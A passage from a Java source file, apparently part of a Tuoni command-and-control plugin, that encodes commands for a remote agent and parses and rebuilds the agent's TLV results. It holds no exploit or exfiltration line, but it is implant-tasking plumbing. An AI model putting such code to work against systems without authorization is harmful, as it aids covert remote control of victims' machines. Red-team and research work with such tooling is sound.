        byte[] typeBytes = cmdType.getBytes();
        if (cmdData == null) cmdData = new byte[0];
        byte[] idBytes = ByteBuffer.allocate(4).order(ByteOrder.LITTLE_ENDIAN).putInt(commandId).array();

        int childLen = (1 + 4 + idBytes.length)
                     + (1 + 4 + typeBytes.length)
                     + (1 + 4 + cmdData.length);

        ByteBuffer buf = ByteBuffer.allocate(5 + childLen).order(ByteOrder.LITTLE_ENDIAN);
        buf.put((byte) TLV_CMD_ROOT);
        buf.putInt(childLen);
        buf.put((byte) TLV_CMD_ID);
        buf.putInt(idBytes.length);
        buf.put(idBytes);
        buf.put((byte) TLV_CMD_TYPE);
        buf.putInt(typeBytes.length);
        buf.put(typeBytes);
        buf.put((byte) TLV_CMD_DATA);
        buf.putInt(cmdData.length);
        buf.put(cmdData);
        return buf.array();
    }

    /* ── Agent result TLV parsing ─────────────────────────────────── */

    private static class ParsedResult {
        int commandId;
        boolean success;
        byte[] data;
        String errorMsg;
    }

    /**
     * Parse our agent's result TLV:
     * TLV_RESULT_ROOT (0xA0) [
     *   TLV_RESULT_ID (0x21): command id bytes (4 bytes LE)
     *   TLV_RESULT_STATUS (0x22): 1 byte (1=success, 0=failure)
     *   TLV_RESULT_DATA (0x23): output bytes (optional)
     *   TLV_RESULT_ERROR (0x24): error string (optional)
     * ]
     */
    private ParsedResult parseResultTlv(byte[] data) {
        if (data == null || data.length < 5) return null;

        int offset = 0;
        int rootType = data[offset] & 0xFF;
        offset++;

        /* Check for TLV_RESULT_ROOT wrapper */
        if (rootType != TLV_RESULT_ROOT) {
            log.warn("Result TLV has unexpected root type: 0x{}", Integer.toHexString(rootType));
            /* Try without wrapper */
            offset = 0;
        } else {
            int rootLen = ByteBuffer.wrap(data, offset, 4).order(ByteOrder.LITTLE_ENDIAN).getInt();
            offset += 4;
        }

        ParsedResult result = new ParsedResult();

        while (offset + 5 <= data.length) {
            int type = data[offset] & 0xFF;
            offset++;
            if (offset + 4 > data.length) break;
            int len = ByteBuffer.wrap(data, offset, 4).order(ByteOrder.LITTLE_ENDIAN).getInt();
            offset += 4;
            if (len < 0 || offset + len > data.length) break;

            switch (type) {
                case TLV_RESULT_ID:
                    if (len >= 4) {
                        result.commandId = ByteBuffer.wrap(data, offset, 4)
                            .order(ByteOrder.LITTLE_ENDIAN).getInt();
                    }
                    break;
                case TLV_RESULT_STATUS:
                    if (len >= 1) {
                        result.success = (data[offset] & 0xFF) != 0;
                    }
                    break;
                case TLV_RESULT_DATA:
                    result.data = Arrays.copyOfRange(data, offset, offset + len);
                    break;
                case TLV_RESULT_ERROR:
                    result.errorMsg = new String(data, offset, len).trim();
                    break;
            }
            offset += len;
        }

        return result;
    }

    /**
     * Extract the native type code from a 0x83 (parent|0x03) native command TLV.
     * Returns -1 if parsing fails.
     */
    private static int extractNativeTypeCode(byte[] data) {
        if (data == null || data.length < 10 || (data[0] & 0xFF) != 0x83) return -1;
        int offset = 5; // skip root type + length
        while (offset + 5 <= data.length) {
            int type = data[offset] & 0x7F;
            boolean isParent = (data[offset] & 0x80) != 0;
            offset++;
            int len = ByteBuffer.wrap(data, offset, 4).order(ByteOrder.LITTLE_ENDIAN).getInt();
            offset += 4;
            if (len < 0 || offset + len > data.length) break;
            if (type == 0x02 && !isParent && len >= 4) {
                return ByteBuffer.wrap(data, offset, 4).order(ByteOrder.LITTLE_ENDIAN).getInt();
            }
            if (!isParent) offset += len;
            // parent types: children follow inline, don't skip
        }
        return -1;
    }

    /**
     * Extract the first string parameter from a 0x83 native command TLV.
     * Used for ls directory path. Returns null if not found.
     */
    private static String extractNativeParamString(byte[] data) {
        if (data == null || data.length < 10) return null;
        int offset = 5; // skip root
        while (offset + 5 <= data.length) {
            int type = data[offset] & 0x7F;
            boolean isParent = (data[offset] & 0x80) != 0;
            offset++;
            int len = ByteBuffer.wrap(data, offset, 4).order(ByteOrder.LITTLE_ENDIAN).getInt();
            offset += 4;
            if (len < 0 || offset + len > data.length) break;
            if (type == 0x03 && isParent) {
                // Nested params container — parse children for type 0x01 (string param)
                int pEnd = offset + len;
                while (offset + 5 <= pEnd) {
                    int pt = data[offset] & 0x7F;
                    boolean pp = (data[offset] & 0x80) != 0;
                    offset++;
                    int pl = ByteBuffer.wrap(data, offset, 4).order(ByteOrder.LITTLE_ENDIAN).getInt();
                    offset += 4;
                    if (pl < 0 || offset + pl > pEnd) break;
                    if (pt == 0x01 && !pp && pl > 0) {
                        return new String(data, offset, pl, java.nio.charset.StandardCharsets.UTF_8);
                    }
                    offset += pl;
                }
                break;
            }
            if (!isParent) offset += len;
        }
        return null;
    }

    /**
     * Rebuild a Tuoni server-format result TLV (0x84 parent) with new buffer data.
     * Preserves command ID and status from the original result.
     */
    private byte[] rebuildServerResultTlv(int commandId, byte[] newBuffer, boolean success, String errorMsg) {
        /* Server status mapping: 0=FAILED, 1=ONGOING, 2=SUCCESS/COMPLETE */
        byte[] idBytes = ByteBuffer.allocate(4).order(ByteOrder.LITTLE_ENDIAN).putInt(commandId).array();
        byte[] statusByte = new byte[]{success ? (byte) 2 : (byte) 0};
        byte[] errBytes = errorMsg != null ? errorMsg.getBytes(java.nio.charset.StandardCharsets.UTF_8) : null;

        int innerLen = 5 + 4          // cmd_id (type+len+data)
                     + 5 + (newBuffer != null ? newBuffer.length : 0)  // buffer
                     + 5 + 1;         // status
        if (errBytes != null) innerLen += 5 + errBytes.length;

        ByteBuffer inner = ByteBuffer.allocate(innerLen).order(ByteOrder.LITTLE_ENDIAN);
        inner.put((byte) 0x01).putInt(4).put(idBytes);
        inner.put((byte) 0x02).putInt(newBuffer != null ? newBuffer.length : 0);
        if (newBuffer != null && newBuffer.length > 0) inner.put(newBuffer);
        inner.put((byte) 0x03).putInt(1).put(statusByte);
        if (errBytes != null) {
            inner.put((byte) 0x04).putInt(errBytes.length).put(errBytes);
        }

        byte[] innerArr = inner.array();
        ByteBuffer result = ByteBuffer.allocate(5 + innerArr.length).order(ByteOrder.LITTLE_ENDIAN);
        result.put((byte) 0x84).putInt(innerArr.length).put(innerArr);
        return result.array();
    }

    private static String bytesToHex(byte[] bytes) {
        StringBuilder sb = new StringBuilder(bytes.length * 2);
        for (byte b : bytes) {
            sb.append(String.format("%02x", b & 0xFF));
        }
        return sb.toString();
    }
}
